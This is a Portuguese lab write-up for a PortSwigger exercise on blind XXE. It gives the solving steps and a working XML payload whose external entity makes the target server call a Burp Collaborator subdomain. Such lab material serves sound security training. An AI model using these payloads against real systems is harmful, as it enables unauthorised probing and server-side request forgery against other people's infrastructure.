# Lab 03 — Blind XXE with out-of-band interaction

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction
**Categoria:** XXE

## Objetivo
Provar a existência de XXE cego causando uma requisição DNS/HTTP para um servidor externo controlado (Burp Collaborator), sem que a resposta da aplicação reflita nada.

## Vulnerabilidade
A aplicação processa XML mas não retorna o conteúdo de entidades externas na resposta. A confirmação da vulnerabilidade vem de forma indireta: o servidor realiza uma requisição de rede ao resolver a entidade, e essa interação é registrada no Burp Collaborator.

## Passos para resolver
1. Abrir o Burp Collaborator e copiar o subdomínio gerado.
2. Interceptar a requisição `POST /product/stock`.
3. Substituir o corpo XML pelo payload abaixo, com o subdomínio do Collaborator.
4. Enviar e verificar no painel do Collaborator que chegou uma interação DNS e/ou HTTP.

## Payload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://SEU-SUBDOMINIO.oastify.com"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

## Por que funciona
Mesmo sem retornar o conteúdo na resposta HTTP, o parser XML tenta resolver a entidade fazendo uma requisição de rede para o domínio especificado. Essa requisição sai do servidor alvo e chega ao Collaborator, provando a execução de SSRF cego. A resolução DNS antecede o HTTP, então pelo menos a consulta DNS sempre é observável — mesmo que a requisição HTTP seja bloqueada por firewall de saída.
